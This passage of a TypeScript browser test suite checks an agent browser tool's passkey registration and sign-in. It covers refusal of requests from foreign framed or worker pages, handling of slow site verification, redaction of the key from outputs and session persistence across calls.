          `http://127.0.0.1:${servers.loopback.port}/install`,
        );
        await titleBecomes(installer, "installed");
        await before.close();

        servers.hits.clear();
        const context = await chromium.launchPersistentContext(dir, {
          headless: true,
        });
        const page = await context.newPage();
        const spy = spyOnAuthenticator(page);
        const out = await signInPasskey(page, {
          url: `${origin}/leave-worker`,
          rpId: "localhost",
          credential,
          click: "#go",
          timeoutMs: 5_000,
          waitMs: 1_500,
          onAuthenticator: spy.onAuthenticator,
        });
        spy.stop();
        expect(out.ok).toBe(false);
        if (out.ok) throw new Error("signed in from a worker's page");
        expect(out.error.code).toBe("site_mismatch");
        // Never above the stored count. The poll can miss a call that ends quickly under load
        // (-1, never seen); `asserted`, from the authenticator's own events, is exact.
        expect(spy.seen.maxSignCount).toBeLessThanOrEqual(credential.counter);
        expect(spy.seen.asserted).toBe(0);
        expect(new URL(page.url()).hostname).toBe("localhost");
        expectNothingGotThrough("/anything");
        await context.close();
      } finally {
        rmSync(dir, { recursive: true, force: true });
      }
    }, 30_000);

    test("register: a press that lands in the site framed by a foreign page creates no credential", async () => {
      servers.hits.clear();
      const h = await openBrowser();
      const spy = spyOnAuthenticator(h.page);
      const out = await registerPasskey(h.page, {
        url: `${origin}/leave-create`,
        rpId: "localhost",
        click: FRAMED_MAKE,
        timeoutMs: 2_000,
        waitMs: 1_500,
        onAuthenticator: spy.onAuthenticator,
      });
      spy.stop();
      expect(out.ok).toBe(false);
      if (out.ok) throw new Error("registered from a foreign page");
      expect(out.error.code).toBe("site_mismatch");
      expect(JSON.stringify(out)).not.toContain("keyValue");
      // The authenticator never held a credential, and none was reported made.
      expect(spy.seen.maxCredentials).toBe(0);
      expect(spy.seen.added).toBe(0);
      expect(new URL(h.page.url()).hostname).toBe("localhost");
      expectNothingGotThrough("/foreign-create");
      await h.close();
    }, 20_000);
  },
);

describe.skipIf(!browserAvailable)(
  "SV-08 review 2: done means the site finished with the answer",
  () => {
    let servers: Servers;
    let origin: string;
    beforeAll(() => {
      servers = startServers();
      origin = `http://localhost:${servers.localhost.port}`;
    });
    afterAll(() => {
      servers?.close();
    });

    test("a site slower than the bound is unconfirmed: not signed in, and no key is kept", async () => {
      const credential = await makeCredential(origin);
      servers.verifyDelayMs = 2_500;
      try {
        const h = await openBrowser();
        const signedIn = await signInPasskey(h.page, {
          url: `${origin}/signin-verify`,
          rpId: "localhost",
          credential,
          timeoutMs: 1_000,
          waitMs: 3_000,
        });
        expect(signedIn.ok).toBe(false);
        if (signedIn.ok) throw new Error("signed in before the site said so");
        expect(signedIn.error.code).toBe("unconfirmed");
        // The assertion was made, so its counter is reported for the vault to keep.
        expect(signedIn.result).toEqual({
          signedIn: false,
          origin,
          signCount: credential.counter + 1,
        });
        await h.close();

        const r = await openBrowser();
        const registered = await registerPasskey(r.page, {
          url: `${origin}/register-verify`,
          rpId: "localhost",
          timeoutMs: 1_000,
          waitMs: 3_000,
        });
        expect(registered.ok).toBe(false);
        if (registered.ok)
          throw new Error("kept a passkey the site never saved");
        expect(registered.error.code).toBe("unconfirmed");
        expect(JSON.stringify(registered)).not.toContain("keyValue");
        await r.close();
      } finally {
        servers.verifyDelayMs = 700;
      }
    }, 30_000);
  },
);

describe.skipIf(!browserAvailable)(
  "SV-08: the browser tool's two passkey actions",
  () => {
    let servers: Servers;
    let home: string;

    beforeAll(() => {
      servers = startServers();
      home = mkdtempSync(join(tmpdir(), "sv08-tool-"));
    });
    afterAll(() => {
      servers?.close();
      rmSync(home, { recursive: true, force: true });
    });

    function harness() {
      let tool: { def: ToolDef; handler: Handler } | undefined;
      const registered: string[] = [];
      const profilesDir = join(home, "profiles");
      const launch: BrowserLauncher = async (options) => {
        const { chromium } = await import("playwright");
        return adaptContext(
          await chromium.launchPersistentContext(options.profileDir, {
            headless: true,
            acceptDownloads: true,
            downloadsPath: options.downloadsDir,
          }),
        );
      };
      registerBrowserTool(
        {
          registerTool(def: ToolDef, handler: Handler) {
            tool = { def, handler };
          },
        } as unknown as Parameters<typeof registerBrowserTool>[0],
        {
          home,
          profilesDir,
          launch,
          actionTimeoutMs: 5_000,
          passkeyWaitMs: 5_000,
        },
      );
      const run = (args: Record<string, unknown>): Promise<Output> => {
        if (!tool) throw new Error("not registered");
        const ctx = {
          callId: "call_sv08tool01" as ToolCallId,
          deviceId: "dev_sv08tool01" as DeviceId,
          risk: "exec",
          bot: "bot_sv08tool0001",
          signal: new AbortController().signal,
          progress: () => {},
          registerSecret: (value: string) => registered.push(value),
        };
        return tool.handler(tool.def.params.parse(args), ctx);
      };
      return { run, registered };
    }

    test("register returns the credential, then sign-in returns only signedIn, origin and signCount", async () => {
      const origin = `http://localhost:${servers.localhost.port}`;
      const h = harness();
      const registered = await h.run({
        action: "passkey_register",
        url: `${origin}/register`,
        rpId: "localhost",
      });
      expect(registered.status).toBe("ok");
      const credential = JSON.parse(registered.output) as StoredPasskey;
      expect(credential.rpId).toBe("localhost");
      expect(credential.keyValue).toMatch(/^[A-Za-z0-9_-]+$/);

      const signedIn = await h.run({
        action: "passkey_sign_in",
        url: `${origin}/signin`,
        rpId: "localhost",
        credential,
      });
      expect(signedIn.status).toBe("ok");
      const result = JSON.parse(signedIn.output) as {
        signedIn: boolean;
        origin: string;
        signCount: number;
      };
      expect(result).toEqual({
        signedIn: true,
        origin,
        signCount: credential.counter + 1,
      });
      // The key was registered with the redactor before the browser saw it, and the result
      // has no form of it.
      expect(h.registered).toEqual([credential.keyValue]);
      expect(signedIn.output).not.toContain(credential.keyValue);
      expect(signedIn.output).not.toContain(credential.credentialId);
    }, 20_000);

    test("a site that verifies after 700 ms is signed in for the next call on the same profile", async () => {
      // Review 2: the call used to report success the moment the counter moved and close the
      // browser before the site's `/verify` answered, so its cookie never reached the profile.
      const origin = `http://localhost:${servers.localhost.port}`;
      expect(servers.verifyDelayMs).toBeGreaterThanOrEqual(700);
      const h = harness();
      const profile = "verify";
      const registered = await h.run({
        action: "passkey_register",
        url: `${origin}/register-verify`,
        rpId: "localhost",
        profile,
      });
      expect(registered.status).toBe("ok");
      const credential = JSON.parse(registered.output) as StoredPasskey;
      const afterRegister = await h.run({
        action: "extract",
        url: `${origin}/whoami`,
        profile,
      });
      expect(afterRegister.output).toContain("anonymous registered");

      const signedIn = await h.run({
        action: "passkey_sign_in",
        url: `${origin}/signin-verify`,
        rpId: "localhost",
        credential,
        profile,
      });
      expect(signedIn.status).toBe("ok");
      expect(JSON.parse(signedIn.output)).toMatchObject({ signedIn: true });
      const next = await h.run({
        action: "extract",
        url: `${origin}/whoami`,
        profile,
      });
      expect(next.status).toBe("ok");
      expect(next.output).toContain("signed in registered");
    }, 30_000);

    test("a short request between polls restarts the quiet period, so a chained verify still signs in", async () => {
      // Review 2, iteration 2: `/prepare` starts and ends between two polls; the old wait
      // never saw it and reported success ~540 ms after the answer, before `/verify`.
      const origin = `http://localhost:${servers.localhost.port}`;
      const h = harness();
      const profile = "chained";
      const registered = await h.run({
        action: "passkey_register",
        url: `${origin}/register-verify`,
        rpId: "localhost",
        profile,
      });
      expect(registered.status).toBe("ok");
      const credential = JSON.parse(registered.output) as StoredPasskey;
      const signedIn = await h.run({
        action: "passkey_sign_in",
        url: `${origin}/signin-chained`,
        rpId: "localhost",
        credential,
        profile,
      });
      expect(signedIn.status).toBe("ok");
      expect(JSON.parse(signedIn.output)).toMatchObject({ signedIn: true });
      const next = await h.run({
        action: "extract",
        url: `${origin}/whoami`,
        profile,
      });
      expect(next.output).toContain("signed in registered");
    }, 30_000);

    test("a click is passed through to the page, so a button-led site registers", async () => {
      const origin = `http://localhost:${servers.localhost.port}`;
      const h = harness();
      const registered = await h.run({
        action: "passkey_register",
        url: `${origin}/register-click`,
        rpId: "localhost",
        click: "#add",
      });
      expect(registered.status).toBe("ok");
      const credential = JSON.parse(registered.output) as StoredPasskey;
      expect(credential.rpId).toBe("localhost");
      expect(credential.keyValue).toMatch(/^[A-Za-z0-9_-]+$/);
    }, 20_000);

    test("an action the fake page lacks says unsupported instead of throwing", async () => {
      const fakeHome = mkdtempSync(join(tmpdir(), "sv08-fake-"));
      let tool: { def: ToolDef; handler: Handler } | undefined;
      registerBrowserTool(
        {
          registerTool(def: ToolDef, handler: Handler) {
            tool = { def, handler };
          },
        } as unknown as Parameters<typeof registerBrowserTool>[0],
        {
          home: fakeHome,
          profilesDir: join(fakeHome, "profiles"),
          launch: async () => ({
            newPage: async () => ({
              goto: async () => {},
              click: async () => {},
              fill: async () => {},
              press: async () => {},
              innerText: async () => "",
              title: async () => "",
              url: () => "https://example.com/",
              screenshot: async () => {},
              close: async () => {},
            }),
            close: async () => {},
          }),
        },
      );
      if (!tool) throw new Error("not registered");
      const out = await tool.handler(
        tool.def.params.parse({
          action: "passkey_register",
          url: "https://example.com/register",
          rpId: "example.com",
        }),
        {
          callId: "call_sv08fake01",
          deviceId: "dev_sv08fake01",
          risk: "exec",
          bot: "bot_sv08tool0001",
          signal: new AbortController().signal,
          progress: () => {},
          registerSecret: () => {},
        },
      );
      expect(out.status).toBe("error");
      expect(out.error?.code).toBe("unsupported");
      rmSync(fakeHome, { recursive: true, force: true });
    }, 20_000);
  },
);
